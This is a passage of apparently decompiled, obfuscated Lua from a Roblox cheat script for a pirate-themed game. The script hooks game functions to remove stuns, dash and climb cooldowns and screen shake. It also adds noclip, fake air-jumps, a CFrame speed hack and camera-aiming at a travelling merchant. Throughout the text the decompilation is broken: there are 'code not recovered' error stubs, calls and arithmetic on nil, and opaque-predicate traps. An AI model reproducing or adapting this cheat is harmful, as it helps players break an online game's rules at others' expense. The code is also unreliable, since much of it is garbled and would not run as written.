						return
					end
					state = 24
				end
			elseif state == 19 then
				if not (s11) then
					return
				end
				state = 24
			elseif state == 24 then
				if s13_1 then
					local stun = Character:FindFirstChild("Stun")
					if stun then
						s2_9 = stun
						if pcall(function()
							s2_9:Destroy()
						end) then
							local genv37 = getgenv()
							genv37.StunsCleared = (getgenv().StunsCleared or 0) + 1
						end
					else
						s2_9 = r22:FindFirstChild("Stun")
						if s2_9 then
							if pcall(function()
								s2_9:Destroy()
							end) then
								local genv37 = getgenv()
								genv37.StunsCleared = (getgenv().StunsCleared or 0) + 1
							end
						end
					end
					pcall((fab_7()))
				end
				state = 33
			elseif state == 294 then
				chooseNextState14()
			end
		end
	end)
end
task.spawn(r3_172)
getgenv().StunMoverWhitelist = getgenv().StunMoverWhitelist or { geppo = true, rolling = true }
r2_327 = getgenv()
r4_209 = getgenv().StunNames
if not (r4_209) then
	r4_209 = { Stun = true, StunFolder = true }
	r800002_23 = r800002_23 + r800001_26 - 3762737226
end
r2_327.StunNames = r4_209
r12_15 = (function(upv1, upv2, upv3)
	return function(r4)
		for _, r8_1 in ipairs(upv1) do
			pcall(function()
				r8_1:Disconnect()
			end)
		end
		upv1 = {}
		if r4 then
			upv1[#upv1 + 1] = r4.DescendantAdded:Connect(upv2)
			for _, r4_2 in ipairs(r4:GetDescendants()) do
				pcall(upv3, r4_2)
			end
			return
		end
	end
end)(r4, r11, r10)
getgenv().RehookAntiStun = function(...)
	r12(r22.Character)
end
local characterAdded = r22_3.CharacterAdded
characterAdded:Connect((function(upv1)
	return function(r24)
		r24:WaitForChild("HumanoidRootPart", 10)
		upv1(r24)
	end
end)(r12))
if r22_3.Character then
	r12_15(r22_3.Character)
end
getgenv().CooldownRewind = getgenv().CooldownRewind or 10
getgenv().DashCooldownsBeaten = getgenv().DashCooldownsBeaten or 0
local r9_34 = rawget
r800001_27 = r800001_26 // 6
if not (r9_34(getgenv(), "getupvalue")) then
	error("code not recovered")
end
if not (rawget(getgenv(), "setupvalue")) then
	error("code not recovered")
end
local r60_2 = function(...)
	r132.Heartbeat:Connect(function()
		local s10 = getgenv().NoDashCooldown == true
		local s12 = getgenv().NoClimbCooldown == true
		if (not s10) and not s12 then
			return
		end
		if not r4() then
			return
		end
		local Character = r22.Character
		if Character then
			local Humanoid = Character:FindFirstChildOfClass("Humanoid")
			if Humanoid then
				if Humanoid.Health <= 0 then
					return
				end
				if s10 then
					if r12(r11("Dash")) then
						local genv = getgenv()
						local DashCooldownsBeaten = getgenv().DashCooldownsBeaten
						genv.DashCooldownsBeaten = (DashCooldownsBeaten or 0) + 1
						if s12 then
							r12(r11("Climb"))
							return
						end
					elseif s12 then
						r12(r11("Climb"))
						return
					end
				elseif s12 then
					r12(r11("Climb"))
					return
				end
				return
			end
		end
		return
	end)
end
task.spawn(r60_2)
getgenv().NoScreenShake = getgenv().NoScreenShake == true
getgenv().NoShakeCameraOffset = getgenv().NoShakeCameraOffset ~= false
getgenv().ShakesBlocked = getgenv().ShakesBlocked or 0
local _ = function(r14)
	local r2, r3 = pcall(function()
		return r14.Enabled
	end)
	if r2 then
		if r3 ~= nil then
			return r3 == true
		end
		return true
	end
	return true
end
r800002_24 = r800002_23 + r800001_27
r1_15 = r1_14 + r800002_24
local r147_2 = (function(upv1, upv2, upv3, upv4, upv5, upv6, upv7, upv9, upv10, upv11)
	return function(...)
		if upv1 then
			return upv2(), 0
		end
		upv1 = true
		pcall(function()
			local s8 = upv3:FindFirstChild("Stats" .. upv4.Name)
			if not (s8) then return end
			local settings = s8:FindFirstChild("Settings")
			if settings then
				local cameraShake = settings:FindFirstChild("CameraShake")
				if cameraShake then
					upv5 = cameraShake.Value
					cameraShake.Value = false
					return
				end
			end
		end)
		local r10 = upv2()
		local r2 = type(hookfunction)
		local r8
		if upv11 == 273031389 or r2 ~= "function" then
			r8 = 0
			if getgenv().NoShakeHookWarned ~= true then
				getgenv().NoShakeHookWarned = true
			end
		else
			local r2_1, r3_1, r4 = ipairs(upv6())
			r8 = 0
			for _, r4_2 in r2_1, r3_1, r4 do
				if upv7(r4_2) then
					r8 += 1
				end
			end
		end
		local r2_2 = getgenv()
		if upv11 + 209710078 == 97013572 then
			upv11 = bit32.bxor(upv11, 1443797671)
		end
		if r2_2.NoShakeCameraOffset ~= false then
			if upv9 then
				return r10, r8
			end
			local renderStepped = upv10.RenderStepped
			local r4_4 = function()
				if getgenv().NoScreenShake ~= true then
					return
				end
				local character = upv4.Character
				if character then
					local humanoid = character:FindFirstChildOfClass("Humanoid")
					if humanoid and humanoid.CameraOffset.Magnitude > 0.01 then
						humanoid.CameraOffset = Vector3.zero
						return
					end
				end
			end
			upv9 = renderStepped:Connect(r4_4)
			return r10, r8
		end
		return r10, r8
	end
end)(r2, r61, r130, r22, r3, r59, r12, r4, r132, r146)
local r154_5 = (function(upv1, upv2, upv3, upv4, upv6, upv7, upv8, upv9, upv10)
	return function(...)
		local r4 = upv1
		if upv10 + 11521495 == 456144205 then
			upv10 = bit32.bxor(upv10, 3284866225)
		end
		local r4_1 = r4(1536)
		if upv10 + 78614766 ~= 18088591 and not (r4_1 > 5491) then
			while true do
			end
			return
		end
		if upv2 then
			upv2 = false
			if upv3 then
				pcall(function()
					upv3:Disconnect()
				end)
				upv3 = nil
			end
			for _, r5_1 in ipairs(upv4) do
				pcall(function()
					r5_1["8\19\28\31\17\24"](r5_1)
				end)
			end
			upv4 = {}
			local r14 = 0
			for r9, r10 in pairs(upv6) do
				if pcall(hookfunction, r9, r10) then
					r14 += 1
				end
			end
			upv6 = {}
			if upv7 ~= nil then
				pcall(function()
					local s8 = upv8:FindFirstChild("Stats" .. upv9.Name)
					if not (s8) then return end
					local settings = s8:FindFirstChild("Settings")
					if settings then
						local cameraShake = settings:FindFirstChild("CameraShake")
						if cameraShake then
							cameraShake.Value = upv7
							return
						end
					end
					return
				end)
				upv7 = nil
				return r14
			end
			return r14
		end
		return 0
	end
end)(r163, r2, r4, r10, r9, r3, r130, r22, r148)
getgenv().RefreshNoScreenShake = (function(upv1, upv3)
	return function(...)
		if getgenv().NoScreenShake ~= true then
			local r3 = upv3()
			if getgenv()["7\20\0285\20(\19\26\16\30"] ~= false then
				r3 = r3 or 0
				return false
			end
			return false
		end
		local r3_1
		r3_1, r3_1 = upv1()
		if getgenv()["7\20\0285\20(\19\26\16\30"] ~= false then
		end
		return true
	end
end)(r147, r154)
local r156_3 = function(...)
	while task.wait(2) do
		if getgenv().NoScreenShake ~= true then
			if r2 then
				r154()
			end
		else
			r147()
		end
	end
end
task.spawn(r156_3)
if getgenv().NoScreenShake == true then
	task.spawn(getgenv().RefreshNoScreenShake)
end
getgenv().ClimbNoclipFix = getgenv().ClimbNoclipFix ~= false
r2_334 = getgenv()
r4_213 = getgenv().ClimbNoclipGroups
if not (r4_213) then
	r4_213 = { noclip = true, playerToPart = true }
	r10_39 = true
	if r1_15 + 420468788 == 344515830 then
		error("code not recovered")
	end
	r4_213.collidePlyNoEnv = r10_39
end
r2_334.ClimbNoclipGroups = r4_213
getgenv().ClimbNoclipGrace = getgenv().ClimbNoclipGrace or 1.5
getgenv().ClimbNoclipHome = getgenv().ClimbNoclipHome or "Players"
r2_337 = getgenv()
r4_216 = getgenv().ClimbNoclipFixes
if not (r4_216) then
	r800002_24 = bit32.bxor(bit32.bor(r800002_24, 2153626910), 801816)
	r4_216 = 0
end
r2_337.ClimbNoclipFixes = r4_216
task.spawn((function(upv2, upv3)
	return function(...)
		local r14, character, r6_1, r2, r15, r4, r6_2, r16, r12, r2_2, r3_2, r4_1, stateC19, stateT19, stateF19, r2_3, climbNoclipGrace, r6_5, r7, r8, stateC31, stateT31, stateF31, r4_2
		r14 = nil
		while true do
			local exitBranch
			while true do
				if not (task.wait(0.5)) then
					return
				end
				if getgenv().ClimbNoclipFix ~= false then
					character = upv2.Character
					if character then
						r6_1 = character:FindFirstChildOfClass("Humanoid")
					else
						r6_1 = character
					end
					r2 = not character
					if character then
						if not r6_1 or r6_1.Health <= 0 then
							exitBranch = 1
							break
						end
						break
					end
					if r2 or r6_1.Health <= 0 then
						exitBranch = 2
						break
					end
					break
				end
				r14 = nil
			end
			if exitBranch == 1 then
				r14 = nil
				continue
			end
			if exitBranch == 2 then
				r14 = nil
				continue
			end
			r15 = nil
			if upv3 then
				local r2_1, r3
				r2_1, r3, r4 = pcall(upv3)
				r6_2 = r3
				if r2_1 then
					r15 = r4
					if r6_2 then
						r14 = nil
						continue
					else
					end
				else
				end
			else
			end
			r16 = getgenv().ClimbNoclipGroups or {}
			r12 = {}
			r2_2, r3_2, r4_1 = ipairs(character:GetDescendants())
			local exitBranch
			while true do
				r3_3, r4_2 = stateF19(stateT19, stateC19)
				if r3_3 == nil then
					if #r12 ~= 0 then
						if not (r14) then
							r14 = tick()
						end
						r2_3 = tick() - r14
						climbNoclipGrace = getgenv().ClimbNoclipGrace
						if climbNoclipGrace then
							if r2_3 < climbNoclipGrace then
								exitBranch = 3
								break
							end
							break
						end
						if r2_3 < 1.5 then
							exitBranch = 4
							break
						end
						break
					end
					r14 = nil
					exitBranch = 5
					break
				end
				stateC19 = r3_3
				if r4_2:IsA("BasePart") and r16[r4_2.CollisionGroup] then
					r12[#r12 + 1] = r4_2
				else
				end
			end
			if exitBranch == 3 then
				continue
			end
			if exitBranch == 4 then
				continue
			end
			if exitBranch == 5 then
				continue
			end
			if not (getgenv().ClimbNoclipHome) then
			end
			r6_5, r7, r8 = ipairs(r12)
			while true do
				r7_1, r8_1 = stateF31(stateT31, stateC31)
				if r7_1 == nil then
					if type(r15) == "table" then
						pcall(function() r15.CollisionApplied = false end)
					end
					getgenv().ClimbNoclipFixes = (getgenv().ClimbNoclipFixes or 0) + 1
					r14 = nil
					break
				end
				stateC31 = r7_1
				local r2_5 = pcall
				local r10_1 = (nil )(table.pack(r8, r3, r4))
				r4_2 = bit32.bxor(109601121, (bit32.bxor(736229982, nil )))
				r2_5(r10_1)
			end
		end
	end
end)(r22, r31))
getgenv().FakeGeppoPower = getgenv().FakeGeppoPower or 60
getgenv().FakeGeppoCooldown = getgenv().FakeGeppoCooldown or 0.25
getgenv().FakeGeppoJumps = getgenv().FakeGeppoJumps or 0
local r2_342 = task.spawn
r800001_28 = r800002_24
r2_342(function(...)
	do
		local r22, r67, upv3
		local function fn71(...)
			if getgenv().FakeGeppo ~= true then
				return
			end
			local Character = r22.Character
			if not Character then
				return
			end
			local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
			local Humanoid = Character:FindFirstChildOfClass("Humanoid")
			if HumanoidRootPart then
				if Humanoid then
					if Humanoid.Health <= 0 then
						return
					end
					local ScriptOwnsMovement = getgenv().ScriptOwnsMovement
					if (type(ScriptOwnsMovement) == "function") and (ScriptOwnsMovement(HumanoidRootPart, Humanoid) == true) then
						return
					end
					if Humanoid.FloorMaterial ~= Enum.Material.Air then
						return
					end
					if Humanoid.PlatformStand then
						return
					end
					if Humanoid:GetState() ~= Enum.HumanoidStateType.Seated then
						local r3_2 = tick()
						local r5_3 = r3_2 - r67
						local fakeGeppoCooldown = tonumber(getgenv().FakeGeppoCooldown)
						if fakeGeppoCooldown then
							if r5_3 < fakeGeppoCooldown then
								return
							end
						elseif r5_3 < 0.25 then
							return
						end
						r67 = r3_2
						pcall(function()
							if getgenv().TriggerGeppoOrStam then
								local CFrame = HumanoidRootPart.CFrame
								getgenv().TriggerGeppoOrStam(CFrame)
								return
							end
						end)
						pcall(function()
							local AssemblyLinearVelocity = HumanoidRootPart.AssemblyLinearVelocity
							HumanoidRootPart.AssemblyLinearVelocity =
								Vector3.new(AssemblyLinearVelocity.X, tonumber(getgenv().FakeGeppoPower) or 60, AssemblyLinearVelocity.Z)
						end)
						getgenv().FakeGeppoJumps = (getgenv().FakeGeppoJumps or 0) + upv3[79]
						return
					end
					return
				end
				return
			end
			return
		end
		do
			local r22, r67
			local function fn563(...)
				local AssemblyLinearVelocity = r22.AssemblyLinearVelocity
				local new = Vector3.new
				local x = AssemblyLinearVelocity.X
				local r3 = tonumber(getgenv().FakeGeppoPower) or 60
				if r67 + 356667522 == 174317825 then
					r67 = bit32.bxor(r67, 4032921033)
				end
				r22.AssemblyLinearVelocity = new(x, r3, AssemblyLinearVelocity.Z)
			end
		end
	end
	local r4 = 0
	game:GetService("UserInputService").JumpRequest:Connect(function()
		if getgenv().FakeGeppo ~= true then
			return
		end
		local Character = r22.Character
		if not Character then
			return
		end
		local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
		local humanoid = Character:FindFirstChildOfClass("Humanoid")
		if HumanoidRootPart then
			if humanoid then
				if humanoid.Health <= 0 then
					return
				end
				local scriptOwnsMovement = getgenv().ScriptOwnsMovement
				local s3_2, s5_3, s3_3, s9_1, s6_5, s7_1
				local function fab_9()
					return function()
						if getgenv().TriggerGeppoOrStam then
							local CFrame = HumanoidRootPart.CFrame
							getgenv().TriggerGeppoOrStam(CFrame)
							return
						end
					end
				end
				if type(scriptOwnsMovement) ~= "function" then
					if humanoid.FloorMaterial ~= Enum.Material.Air then
						return
					end
					if humanoid.PlatformStand then
						return
					end
					if humanoid:GetState() ~= Enum.HumanoidStateType.Seated then
						s3_2 = tick()
						s5_3 = s3_2 - r4
						local fakeGeppoCooldown = tonumber(getgenv().FakeGeppoCooldown)
						if fakeGeppoCooldown then
							if s5_3 < fakeGeppoCooldown then
								return
							end
							r4 = s3_2
							pcall((fab_9()))
							pcall(function()
								local t1 = HumanoidRootPart.AssemblyLinearVelocity
								HumanoidRootPart.AssemblyLinearVelocity = Vector3.new(t1.X, tonumber(getgenv().FakeGeppoPower) or 60, t1.Z)
							end)
							s3_3 = getgenv()
							s9_1 = getgenv().FakeGeppoJumps
							s9_1 = s9_1 or 0
							s3_3.FakeGeppoJumps = s9_1 + 1
							return
						end
						if s5_3 < 0.25 then
							return
						end
						r4 = s3_2
						s6_5 = fab_9()
						pcall(s6_5)
						s7_1 = function()
							local t1 = HumanoidRootPart.AssemblyLinearVelocity
							HumanoidRootPart.AssemblyLinearVelocity = Vector3.new(t1.X, tonumber(getgenv().FakeGeppoPower) or 60, t1.Z)
						end
						pcall(s7_1)
						s3_3 = getgenv()
						s9_1 = getgenv().FakeGeppoJumps or 0
						s3_3.FakeGeppoJumps = s9_1 + 1
						return
					end
				else
					if scriptOwnsMovement(HumanoidRootPart, humanoid) == true then
						return
					end
					if humanoid.FloorMaterial ~= Enum.Material.Air then
						return
					end
					if humanoid.PlatformStand then
						return
					end
					if humanoid:GetState() ~= Enum.HumanoidStateType.Seated then
						s3_2 = tick()
						s5_3 = s3_2 - r4
						local fakeGeppoCooldown = tonumber(getgenv().FakeGeppoCooldown)
						if fakeGeppoCooldown then
							if s5_3 < fakeGeppoCooldown then
								return
							end
							r4 = s3_2
							s6_5 = fab_9()
							pcall(s6_5)
							s7_1 = function()
								local t1 = HumanoidRootPart.AssemblyLinearVelocity
								HumanoidRootPart.AssemblyLinearVelocity = Vector3.new(t1.X, tonumber(getgenv().FakeGeppoPower) or 60, t1.Z)
							end
							pcall(s7_1)
							s3_3 = getgenv()
							s9_1 = getgenv().FakeGeppoJumps or 0
							s3_3.FakeGeppoJumps = s9_1 + 1
							return
						end
						if s5_3 < 0.25 then
							return
						end
						r4 = s3_2
						s6_5 = fab_9()
						pcall(s6_5)
						s7_1 = function()
							local t1 = HumanoidRootPart.AssemblyLinearVelocity
							HumanoidRootPart.AssemblyLinearVelocity = Vector3.new(t1.X, tonumber(getgenv().FakeGeppoPower) or 60, t1.Z)
						end
						pcall(s7_1)
						getgenv().FakeGeppoJumps = (getgenv().FakeGeppoJumps or 0) + 1
						return
					end
				end
				return
			end
			return
		end
		return
	end)
end)
r2_343 = getgenv()
r4_220 = getgenv().TweenWalkAnimIds or {
		walk = "rbxassetid://13630769186",
		run = "rbxassetid://17650838050",
	}
r2_343.TweenWalkAnimIds = r4_220
local r3_176 = function(...)
	do
		do
			local r67, r132
			local function fnR3689(...)
				return r67:LoadAnimation(r132)
			end
		end
	end
	local r7 = nil
	local r8 = nil
	local r9 = 0
	local r11 = function(arg1)
		local s1 = math.clamp(arg1, 0, 1)
		return s1 * s1 * (3 - 2 * s1)
	end
	local r5
	local r13 = function()
		if r5 and r5.IsPlaying then
			r5:Stop(0.15)
		end
		if r7 and r7.IsPlaying then
			r7:Stop(0.15)
			return
		end
	end
	local r14 = function(s27, s28)
		local animation = Instance.new("Animation")
		animation.AnimationId = s28
		local s1, s2 = pcall(function()
			return s27:LoadAnimation(animation)
		end)
		if s1 then
			if s2 then
				s2.Priority = Enum.AnimationPriority.Movement
				s2.Looped = true
				return s2
			end
			return nil
		end
		return nil
	end
	local r3
	r132.Heartbeat:Connect(function(arg1)
		local state = 1
		local s6, Character, s7_1, Humanoid, s10_1, position, s17, s14, s13, s9_3, s10_3, s800001, s10_4, s6_1, s10_5, s8_2, s9_6, s4_1, s10_6, s16_1, s20, s800001_1, s6_5, s7_2, s8_4, stateC40, stateT40, stateF40, s8_5, s12, s17_2, s9_8, s8_7, s8_6, s8_8
		while true do
			if state == 1 then
				s6 = arg1
				Character = r22.Character
				if Character then
					s7_1 = Character:FindFirstChild("HumanoidRootPart")
					Humanoid = Character:FindFirstChildOfClass("Humanoid")
					if Humanoid then
						s10_1 = Humanoid:FindFirstChildOfClass("Animator")
					else
						s10_1 = Humanoid
					end
					if s7_1 then
						if (Humanoid) and (s10_1) then
							if Humanoid.Health <= 0 then
								r13()
								r8 = nil
								r9 = 0
								return
							else
								local function computeResult13()
									s10_4 = s10_3.X
									s10_3 = s9_3 - s10_4
									s14 = s13(s10_3, 0, position.Z - r8.Z)
									s17 = s14.Magnitude / s6
									s9_3 = not s14
									if s9_3 then
										return 2
									else
										if s17 > 250 then
											s17 = 0
										end
										return 1
									end
								end
								if r3 ~= s10_1 then
									r13()
									r3 = s10_1
									r5 = r14(s10_1, getgenv().TweenWalkAnimIds.walk)
									r7 = r14(s10_1, getgenv().TweenWalkAnimIds.run)
									r8 = nil
									s800001 = nil + 1579425571 + 2715541725
									position = s7_1.Position
									s17 = 0
									s14 = Vector3.zero
									if (r8) and (s6 > 0) then
										s13 = Vector3.new
										s9_3 = position.X
										s10_4 = r8
										s800001(nil)
										s10_3 = s9_3 - s10_4
										s14 = s13(s10_3, 0, position.Z - r8.Z)
										s17 = s14.Magnitude / s6
										s9_3 = not s14
										if s9_3 then
											while true do
												local exitBranch = computeResult13()
												if exitBranch == 1 then
													break
												elseif exitBranch == 2 then
													continue
												end
											end
										else
											if s17 > 250 then
												s17 = 0
											end
										end
									end
								else
									position = s7_1.Position
									s17 = 0
									s14 = Vector3.zero
									if (r8) and (s6 > 0) then
										s13 = Vector3.new
										s9_3 = position.X
										s10_3 = r8
										while true do
											local exitBranch = computeResult13()
											if exitBranch == 1 then
												break
											elseif exitBranch == 2 then
												continue
											end
										end
									end
								end
								r8 = position
								r9 += (s17 - r9) * math.clamp(s6 * 10, 0, 1)
								s6_1 = getgenv().ScriptOwnsMovement(s7_1, Humanoid)
								if Character:FindFirstChild("Ragdoll") then
									if getgenv().TweenWalkAnim == false then
										r13()
										return
									end
									r13()
									return
								else
									s10_5 = Character:GetAttribute("Ragdoll") == true
									if getgenv().TweenWalkAnim == false then
										r13()
										return
									end
									if not (s6_1) then
										r13()
										return
									end
									if s10_5 then
										r13()
										return
									end
									if s7_1.Anchored then
										r13()
										return
									end
									if not (r5) then
										r13()
										return
									end
									if not (r7) then
										r13()
										return
									end
									s8_2 = r11((r9 - 0.5) / 7.5)
									s9_6 = (r9 - 18) / 7
									s4_1 = 1015914831
									if not r11 then
										local s6_3 = r11(s9_6)
										s10_6 = s8_2 * (1 - s6_3)
										s16_1 = s8_2 * s6_3
									else
										local s6_4 = r11(s9_6)
										s10_6 = s8_2 * (1 - s6_4)
										s16_1 = s8_2 * s6_4
									end
									s20 = 1
									if s17 > 1 then
										local LookVector = s7_1.CFrame.LookVector
										s800001_1 = s800001 // s4_1
										if Vector3.new(LookVector.X, 0, LookVector.Z):Dot(s14.Unit) < -0.1 then
											s20 = -1
										end
										s800001 = s800001_1 + 2821383936
									end
									local s18 = ipairs
									local s17_1 = {}
									local s8_3 = { r5, s10_6, math.clamp(r9 / 12, 0.6, 1.5) }
									local s9_7 = { r7, s16_1, math.clamp(r9 / 25, 1, 3) }
									s17_1[1] = s8_3
									s17_1[2] = s9_7
									s6_5, s7_2, s8_4 = s18(s17_1)
									stateF40, stateT40, stateC40 = s6_5, s7_2, s8_4
								end
								state = 40
							end
						else
							r13()
							r8 = nil
							r9 = 0
							return
						end
					else
						r13()
						r8 = nil
						r9 = 0
						return
					end
				else
					s7_1 = Character
					r13()
					r8 = nil
					r9 = 0
					return
				end
			elseif state == 40 then
				s7_3, s8_5 = stateF40(stateT40, stateC40)
				if s7_3 ~= nil then
					stateC40 = s7_3
				else
					return
				end
				s12 = s8_5[1]
				s17_2 = s8_5[2]
				s9_8 = s8_5[3] * s20
				if s17_2 <= 0.01 then
					state = 58
				else
					state = 44
				end
			elseif state == 58 then
				if s12.IsPlaying then
					s12:Stop(0.15)
					local t313_678_1 = v_1()
					if t313_678_1 then
						s8_5 = t313_678_1[3]
					else
						return
					end
					s12 = s8_5[1]
					s17_2 = s8_5[2]
					s9_8 = s8_5[3] * s20
					if s17_2 <= 0.01 then
						state = 58
					else
						state = 44
					end
				else
					state = 59
				end
			elseif state == 59 then
				local t197_655_1 = v_1()
				if t197_655_1 then
					s8_6 = t197_655_1[3]
				else
					return
				end
				while true do
					s12 = s8_6[1]
					s17_2 = s8_6[2]
					s9_8 = s8_6[3] * s20
					if s17_2 <= 0.01 then
						state = 58
						break
					end
					if not (s12.IsPlaying) then
						state = 76
						break
					end
					if math.abs(s12.WeightTarget - s17_2) > 0.02 then
						state = 69
						break
					end
					if not (math.abs(s12.Speed - s9_8) > 0.05) then
						state = 59
						break
					end
					s12:AdjustSpeed(s9_8)
					local t309_818_1 = v_1()
					if not (t309_818_1) then
						return
					end
					s8_6 = t309_818_1[3]
				end
			elseif state == 76 then
				s12:Play(0.15, s17_2, s9_8)
				if math.abs(s12.WeightTarget - s17_2) > 0.02 then
					s12:AdjustWeight(s17_2, 0.1)
				end
				state = 70
			elseif state == 77 then
				if math.abs(s12.WeightTarget - s17_2) > 0.02 then
					s12:AdjustWeight(s17_2, 0.1)
				end
				state = 70
			elseif state == 70 then
				if math.abs(s12.Speed - s9_8) > 0.05 then
					s12:AdjustSpeed(s9_8)
					local t309_789_1 = v_1()
					if t309_789_1 then
						s8_8 = t309_789_1[3]
					else
						return
					end
					while true do
						s12 = s8_8[1]
						s17_2 = s8_8[2]
						s9_8 = s8_8[3] * s20
						if not (s17_2 <= 0.01) then
							if not (s12.IsPlaying) then
								s12:Play(0.15, s17_2, s9_8)
							end
							state = 77
							break
						end
						if not (s12.IsPlaying) then
							state = 40
							break
						end
						s12:Stop(0.15)
						local t313_835_1 = v_1()
						if not (t313_835_1) then
							return
						end
						s8_8 = t313_835_1[3]
					end
				else
					state = 40
				end
			elseif state == 69 then
				s12:AdjustWeight(s17_2, 0.1)
				state = 70
			elseif state == 44 then
				if s12.IsPlaying then
					if math.abs(s12.WeightTarget - s17_2) > 0.02 then
						state = 69
					else
						if math.abs(s12.Speed - s9_8) > 0.05 then
							s12:AdjustSpeed(s9_8)
							local t309_746_1 = v_1()
							if t309_746_1 then
								s8_5 = t309_746_1[3]
							else
								return
							end
							s12 = s8_5[1]
							s17_2 = s8_5[2]
							s9_8 = s8_5[3] * s20
							if s17_2 <= 0.01 then
								state = 58
							else
								state = 44
							end
						else
							state = 47
						end
					end
				else
					state = 76
				end
			elseif state == 47 then
				local t197_694_1 = v_1()
				if t197_694_1 then
					s8_7 = t197_694_1[3]
				else
					return
				end
				while true do
					s12 = s8_7[1]
					s17_2 = s8_7[2]
					s9_8 = s8_7[3] * s20
					if not (s17_2 <= 0.01) then
						state = 44
						break
					end
					if not (s12.IsPlaying) then
						state = 47
						break
					end
					s12:Stop(0.15)
					local t313_808_1 = v_1()
					if not (t313_808_1) then
						return
					end
					s8_7 = t313_808_1[3]
				end
			end
		end
	end)
end
task.spawn(r3_176)
if getgenv().FastWalkSpeed == 80 then
	error("code not recovered")
end
r3_177 = getgenv()
r2_345 = math.clamp
r10_40 = tonumber(getgenv().FastWalkSpeed) or 60
r11_30 = 0
r12_16 = 80
r3_177.FastWalkSpeed = r2_345(r10_40, r11_30, r12_16)
r3_178 = getgenv()
if r800002_24 == 188102035 then
	if not (r18_8 <= r18_8) then
		error("code not recovered")
	end
else
	r3_178.EnableFastWalk = (function(upv1, upv2, upv3, upv4, upv5)
		return function(r37)
			getgenv().WalkSpeed = r37
			if r37 then
				if upv1 then
					return
				end
				upv2(upv3.Changed)
				upv2(upv3:GetPropertyChangedSignal("CFrame"))
				upv4:BindToRenderStep("FastWalk", 1, function(s22)
					if getgenv().ForceDisableFastWalk then
						return
					end
					if not (getgenv().WalkSpeed) then return end
					if upv3 then
						if upv5 then
							local s21 = math.min(s22, 0.016666666666666666)
							local moveDirection = upv5.MoveDirection
							if moveDirection.Magnitude < 0.05 then
								return
							end
							local s4 = tonumber(getgenv().FastWalkSpeed)
							if s4 then
								if s4 <= 0 then
									return
								end
							else
								s4 = 60
							end
							upv3.CFrame = upv3.CFrame + moveDirection * s21 * s4
							return
						end
						return
					end
					return
				end)
				upv1 = true
				return
			end
			if upv1 then
				upv4:UnbindFromRenderStep("FastWalk")
				upv1 = false
				return
			end
		end
	end)(r2, r93, r133, r132, r134)
	r1_15 += r800001_28
	r800002_24 //= 21
	r11_30 = {
		year = 2026,
		month = 8,
		day = 20,
		hour = 1,
		min = 30,
		sec = 0,
		isdst = false,
	}
	getCurrentMerchantStockId = (function(upv1, upv2)
		return function(...)
			local r2 = os.time(os.date("!*t")) - os.time(upv1)
			if r2 < 0 then
				if upv2 then
					return 1
				end
				return
			end
			return 1 + math.floor(r2 / 1800)
		end
	end)(r11, r167)
	getgenv().AlreadyTweenFishing = false
	getgenv().AlreadyGoToMerchant = false
	getgenv().MerchantRetryDelay = getgenv().MerchantRetryDelay or 60
	getgenv().MerchantRetryAt = 0
	getgenv().MerchantFails = 0
	getgenv().MerchantVisits = 0
	r12_16 = function(...)
		getgenv().MerchantFails = (getgenv().MerchantFails or 0) + 1
		getgenv().MerchantRetryAt = tick() + (getgenv().MerchantRetryDelay or 60)
	end
end
getgenv().MerchantVisitFailed = r12_16
local merchantVisitDone = function(...)
	getgenv().MerchantVisits = (getgenv().MerchantVisits or 0) + 1
	getgenv().AlreadyGoToMerchant = true
	getgenv().MerchantRetryAt = 0
end
getgenv().MerchantVisitDone = merchantVisitDone
local merchantReady = function(...)
	if getgenv().AlreadyGoToMerchant then
		return false
	end
	local r3 = tick()
	local MerchantRetryAt = getgenv().MerchantRetryAt
	if MerchantRetryAt then
		if r3 < MerchantRetryAt then
			return false
		end
	elseif r3 < 0 then
		return false
	end
	return true
end
getgenv().MerchantReady = merchantReady
local r3_179 = function(...)
	while task.wait(0.3) do
		getgenv().newStockId = getCurrentMerchantStockId()
	end
end
task.spawn(r3_179)
local r3_180 = function(...)
	while task.wait(0.3) do
		if getgenv().stockId ~= getgenv().newStockId then
			getgenv().stockId = getgenv().newStockId
			getgenv().AlreadyGoToMerchant = false
			getgenv().MerchantRetryAt = 0
		end
	end
end
task.spawn(r3_180)
task.spawn((function(upv1, upv2, upv4)
	return function(...)
		while task.wait(0.3) do
			local r9 = upv1:FindFirstChild("HUD")
			local r11
			if r9 then
				r9 = r9:FindFirstChild("Main")
				if r9 then
					r9 = r9:FindFirstChild("Peli")
					if r9 then
						r9 = r9:FindFirstChild("TextLabel")
						if r9 then
							if r9.Text then
								r11 = r9.Text:gsub("[^%d]", "") or "0"
							else
								r11 = "0"
							end
						else
							r11 = "0"
						end
					else
						r11 = "0"
					end
				else
					r11 = "0"
				end
			else
				r11 = "0"
			end
			local r8 = tonumber(r11)
			local r6_4 = upv2:FindFirstChild("CompassGuider")
			if r6_4 then
				r6_4 = r6_4:FindFirstChild("Traveling Merchant")
			end
			if getgenv().AutoMerchant and r6_4 and r6_4.Value and r8 and r8 > 0 then
				local currentCamera = workspace.CurrentCamera
				if currentCamera then
					currentCamera.CFrame = CFrame.new(currentCamera.CFrame.Position, r6_4.Value)
				end
				task.wait(5)
			end
		end
		if upv4 >= 7716 then
			while true do
			end
		end
	end
end)(r135, r130, r65))
local r156_4 = (function(upv1, upv2, upv3)
	return function(r37)
		local r38_1 = upv1:FindFirstChild("Stats" .. upv2.Name)
		if r38_1 then
			local inventory = r38_1:FindFirstChild("Inventory")
			local r9
			if inventory then
				r9 = inventory:FindFirstChild("Inventory")
			else
				r9 = inventory
			end
			if r9 and r9.Value then
				if r9.Value ~= "" then
					local r1, r2 = pcall(function()
						return upv3:JSONDecode(r9.Value)
					end)
					local r4_1 = r2
					if r1 then
						if type(r4_1) ~= "table" then
							return 0
						end
						if r4_1[r37] ~= nil then
							if type(r4_1[r37]) ~= "number" then
								if type(r4_1[r37]) ~= "table" then
									return 1
								end
								if r4_1[r37].Amount then
									return r4_1[r37].Amount
								end
								return 1
							end
							return r4_1[r37]
						end
						local r12 = string.lower(string.gsub(r37, "[%s%-_']", ""))
						for r2_2, r3_1 in pairs(r4_1) do
							if string.lower(string.gsub(tostring(r2_2), "[%s%-_']", "")) ~= r12 then
								continue
							end
							if type(r3_1) ~= "number" then
								if type(r3_1) ~= "table" then
									return 1
								end
								if r3_1.Amount then
									return r3_1.Amount
								end
								return 1
							end
							return r3_1
						end
						return 0
					end
					return 0
				end
				return 0
			end
			return 0
		end
		return 0
	end
end)(r130, r22, r136)
local r157_2 = (function(upv1, upv2)
	return function(...)
